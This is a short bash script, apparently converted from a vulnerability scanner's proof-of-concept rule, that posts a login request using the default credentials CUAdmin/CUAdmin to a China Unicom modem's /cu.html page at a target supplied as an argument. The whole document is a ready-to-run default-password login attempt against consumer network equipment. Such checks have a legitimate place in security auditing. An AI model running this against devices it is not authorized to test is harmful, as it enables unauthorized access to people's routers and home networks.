#!/bin/bash
# Converted from pocs\chinaunicom-modem-default-password.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/cu.html" "frashnum=&action=login&Frm_Logintoken=1&Username=CUAdmin&Password=CUAdmin&Username=&Password="
